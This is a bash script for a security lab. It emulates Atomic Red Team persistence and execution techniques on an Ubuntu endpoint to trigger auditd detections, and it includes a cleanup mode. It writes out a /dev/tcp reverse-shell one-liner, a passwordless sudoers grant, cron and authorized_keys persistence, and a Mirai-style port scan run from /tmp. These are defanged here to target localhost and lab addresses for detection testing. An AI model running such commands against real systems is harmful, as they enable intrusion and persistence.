#!/bin/bash
# Emulates the Atomic Red Team Linux tests that exercise this lab's auditd detections, and logs a timeline.
# Run on the Ubuntu endpoint ONLY, as your admin user (it uses sudo):
#     bash run-linux-atomics.sh            # run
#     bash run-linux-atomics.sh --cleanup  # undo
# Each step mirrors the named Atomic test; the commands are written out so you can see exactly what ran.
set -u
TIMELINE=/var/log/soc-lab-attack-timeline.csv
USER_NAME=soclab-atk
[ -f "$TIMELINE" ] || echo "timestamp_utc,technique,test,action" | sudo tee "$TIMELINE" >/dev/null

step() { echo "$(date -u +%Y-%m-%dT%H:%M:%SZ),$1,\"$2\",$3" | sudo tee -a "$TIMELINE"; }

if [ "${1:-}" = "--cleanup" ]; then
  sudo userdel -r "$USER_NAME" 2>/dev/null;              step T1136.001 "Create a user account on a Linux system" cleanup
  sudo rm -f /etc/sudoers.d/soclab;                      step T1548.003 "Sudo usage / sudoers modification" cleanup
  sudo sed -i '/# soc-lab$/d' /etc/crontab;              step T1053.003 "Cron - Add script to /etc/crontab" cleanup
  sudo sed -i '/soc-lab-test-key$/d' /root/.ssh/authorized_keys 2>/dev/null; step T1098.004 "SSH authorized_keys modification" cleanup
  rm -f /tmp/.soclab-bot;                                step T1204.002 "Dropped binary executed from /tmp (IoT bot emulation)" cleanup
  exit 0
fi

# T1136.001  Create local account
step T1136.001 "Create a user account on a Linux system" execute
sudo useradd -M -s /bin/bash "$USER_NAME"
sleep 15

# T1548.003  Sudoers modification
step T1548.003 "Sudo usage / sudoers modification" execute
echo "$USER_NAME ALL=(ALL) NOPASSWD:ALL" | sudo tee /etc/sudoers.d/soclab >/dev/null
sudo chmod 440 /etc/sudoers.d/soclab
sleep 15

# T1053.003  Cron persistence
step T1053.003 "Cron - Add script to /etc/crontab" execute
echo "*/30 * * * * root /bin/true # soc-lab" | sudo tee -a /etc/crontab >/dev/null
sleep 15

# T1098.004  SSH authorized_keys persistence (a comment line only: grants no access)
step T1098.004 "SSH authorized_keys modification" execute
sudo mkdir -p /root/.ssh
echo "# soc-lab-test-key" | sudo tee -a /root/.ssh/authorized_keys >/dev/null
sleep 15

# T1059.004  Netcat listener + bash /dev/tcp reverse shell to localhost (harmless, times out)
step T1059.004 "Bash reverse shell via /dev/tcp" execute
timeout 5 nc -lvnp 4444 >/dev/null 2>&1 &
sleep 1
timeout 3 bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1' 2>/dev/null
wait
sleep 10

# T1204.002  Dropped binary runs from /tmp and scans like an IoT bot (ML syscall detector, rule 100140).
# A copy of bash named like a dropper, so the process's executable really lives in /tmp. It only opens
# TCP connections to lab addresses on telnet/SSH/HTTP ports, Mirai-style, for 30 seconds. No payload.
step T1204.002 "Dropped binary executed from /tmp (IoT bot emulation)" execute
cp /bin/bash /tmp/.soclab-bot
timeout 30 /tmp/.soclab-bot -c '
  for round in $(seq 1 10); do
    for ip in 10.10.1.10 10.10.1.30 127.0.0.1; do
      for port in 23 2323 22 80 8080; do
        (exec 3<>/dev/tcp/$ip/$port) 2>/dev/null &
      done
    done
    sleep 2
  done
  wait' 2>/dev/null
rm -f /tmp/.soclab-bot

echo "Done. Timeline: $TIMELINE"
